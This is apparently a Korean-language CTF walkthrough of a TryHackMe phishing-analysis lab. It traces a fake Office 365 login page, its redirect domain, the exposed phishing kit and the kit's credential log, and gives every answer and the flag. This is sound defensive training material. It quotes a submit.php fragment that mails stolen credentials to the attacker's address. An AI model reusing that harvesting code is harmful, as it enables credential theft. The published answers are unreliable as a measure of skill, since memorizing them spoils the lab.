---
slug: tryhackme-snapped-fishing-line
x: 460
y: -90
title: <tryhackme> Snapped Fishing Line
description: tryhackme Snapped Fishing Line 문제 풀이
date: 2026-12-02
tags:
  - soc
  - tryhackme
  - solved
  - phishing analysis
cover: Phishing Analysis
---

# 1. 실습

> 시나리오

SwiftSpend Financial 사의 IT 부서 직원 입장에서, 여러 부서 직원이 수상한 이메일을 받았다고 신고했습니다. 일부 직원은 이미 자격 증명(ID와 비밀번호)을 입력해서 계정에 접근할 수 없는 상태입니다. 피해가 더 퍼졌을 수 있어 사건이 조사 단계로 에스컬레이션되었습니다. 증거를 분석해 공격 범위를 파악하고 공격자의 수법을 밝혀내는 것이 과제입니다.

## a. 학습 목표

1. **이메일 샘플 분석**: 핵심 아티팩트(발신자, 헤더, URL, 첨부파일 등)를 식별합니다.
2. **피싱 URL 조사**: 링크가 어떤 경로로 리디렉션되는지 파악합니다.
3. **피싱 킷 확보 및 검토**: 공격에 쓰인 피싱 킷을 가져와 살펴봅니다.
4. **CTI 도구 활용**: 위협 인텔리전스 도구로 공격자 정보를 수집합니다.
5. **피싱 킷 심층 분석**: 킷 안에서 추가 침해 지표(IOC)를 찾아냅니다.

## b. 문제

#### Q. Begin reviewing the emails in the `phish-emails` folder on your desktop. Which individual received the email regarding a **Quote for Services Rendered**?

> 바탕화면에 있는 ‘phish-emails’ 폴더에 있는 이메일들을 검토하기 시작하세요. ‘제공된 서비스에 대한 견적서’와 관련된 이메일을 받은 사람은 누구입니까?

- A: William McClean

![](attachments/IMG-20261202143901251.png)

Quote for Services Rendered 이메일 파일을 열어 직접 확인

#### Q. What email address was used by the adversary to send the phishing emails?

> 공격자는 피싱 이메일을 보내기 위해 어떤 이메일 주소를 사용했나요?

- A: `Accounts.Payable@groupmarketingonline.icu`

#### Q. Investigate the attachment in the email addressed to Zoe Duncan. What is the root domain of the redirection URL found within the file?

> 조이 던컨에게 발송된 이메일의 첨부 파일을 조사하십시오. 해당 파일에서 발견된 리디렉션 URL의 루트 도메인은 무엇입니까?

- A: `kennaroads.buzz`

![](attachments/IMG-20261202145349120.png)

![](attachments/IMG-20261202145313533.png)

첨부파일을 찾기 위해 Content 키워드로 검색하여 탐색, 마지막 줄에 아래와 같은 내용이 띄워짐
해당 문자열이 base64로 인코딩되어 있기 때문에 디코딩을 실행

#### Q. Open the attachment in your VM web browser. Which company is the login page impersonating?

> 가상 머신의 웹 브라우저에서 첨부 파일을 열어보세요. 로그인 페이지가 어떤 회사를 사칭하고 있나요?

![408](attachments/IMG-20261202151519894.png)

base64로 디코딩한 리다이렉트 주소를 직접 탐색

`http://kennaroads.buzz/data/Update365/office365/40e7baa2f826a57fcf04e5202526f8bd/?email=zoe.duncan@swiftspend.finance&error`

#### Q. Let’s check if the attacker left any files exposed on the same website. Navigate to the `/data` directory. What is the name of the archive file?

> 공격자가 같은 웹사이트에 노출된 파일을 남겨두었는지 확인해 봅시다. /data 디렉터리로 이동하세요. 아카이브 파일의 이름은 무엇입니까?

![504](attachments/IMG-20261202151936646.png)

`http://kennaroads.buzz/data`에 접속, 디렉터리 리스팅을 볼 수 있다.

#### Q. Download the phishing kit archive to your virtual environment. Using the `sha256sum` command, what is the `SHA256` hash of the file?

> 피싱 키트 아카이브를 가상 환경으로 다운로드하십시오. sha256sum 명령어를 사용하여, 해당 파일의 SHA256 해시는 무엇입니까?

- A: ba3c15267393419eb08c7b2652b8b6b39b406ef300ae8a18fee4d16b19ac9686

![](attachments/IMG-20261202152832061.png)

#### Q. Investigate the file hash from the previous question using [VirusTotal](https://www.virustotal.com/gui/home/search). Aside from **phishing**, what other threat category is assigned to the `ZIP` archive?

> VirusTotal을 사용하여 이전 문제에서 제시된 파일 해시를 분석해 보세요. 피싱 외에도, 해당 ZIP 아카이브에는 어떤 다른 위협 범주가 지정되어 있나요?

- A: trojan

![](attachments/IMG-20261202153430058.png)

#### Q. Review the VirusTotal Details page for the phishing kit. How many files are contained within the archive?

> 해당 피싱 키트의 VirusTotal 상세 정보를 확인해 보세요. 아카이브에는 총 몇 개의 파일이 포함되어 있나요?

- A: 49

![](attachments/IMG-20261202153659427.png)

#### Q. Let’s see if the attacker has exposed any captured credentials. Navigate to the `/data/Update365/` directory and investigate the log file. What is the email address of the user who submitted their credentials more than once?

> 공격자가 탈취한 인증 정보를 공개했는지 확인해 봅시다. /data/Update365/ 디렉터리로 이동하여 로그 파일을 조사해 보세요. 인증 정보를 두 번 이상 제출한 사용자의 이메일 주소는 무엇입니까?

- A: `michael.ascot@swiftspend.finance`

![](attachments/IMG-20261202154345785.png)

`http://kennaroads.buzz/data/Update365/log.txt` 확인

#### Q. Extract the phishing kit archive and locate the `submit.php` file. What email address is used by the adversary to collect compromised credentials?

> 피싱 키트 압축 파일을 압축 해제하고 submit.php 파일을 찾으십시오. 공격자가 유출된 인증 정보를 수집하기 위해 어떤 이메일 주소를 사용합니까?

- A: `m3npat@yandex.com`

submit.php 파일

```
{
$passerr = 1; // 어떤 검사를 통과하면 $passerr를 1로 둠
}

if ($passerr == 0) // 검사 통과 실패 시
{
header("Location: index.php?$url&email=$email&error=2"); - 처음 로그인 화면으로
}
else // 검사 통과 성공 시
{
mail("m3npat@yandex.com",$bron,$message,$lagi); - 메일 전송, 제목, 본문, 헤더
header("Location: retry.php?$url&email=$email&error=2"); - 다시 시도 페이지
}

?>
```

#### Q. Return to the phishing URL and locate the `flag.txt` file. Using [CyberChef](<https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)Reverse('Character')&ieol=CRLF>) to decode the flag, what is the secret value?

> 피싱 URL로 돌아가서 flag.txt 파일을 찾으세요. CyberChef를 사용하여 플래그를 해독했을 때, 비밀 값은 무엇인가요?

- A: `THM{pL4y_w1Th_tH3_URL}`

![](attachments/IMG-20261202162034943.png)

![](attachments/IMG-20261202162100189.png)

URL(`http://kennaroads.buzz/data/Update365/office365/flag.txt`)에 접속 base64로 인코딩된 url를 [CyberChef](<https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)Reverse('Character')&ieol=CRLF>)를 활용하여 디코딩 후 정답 제출
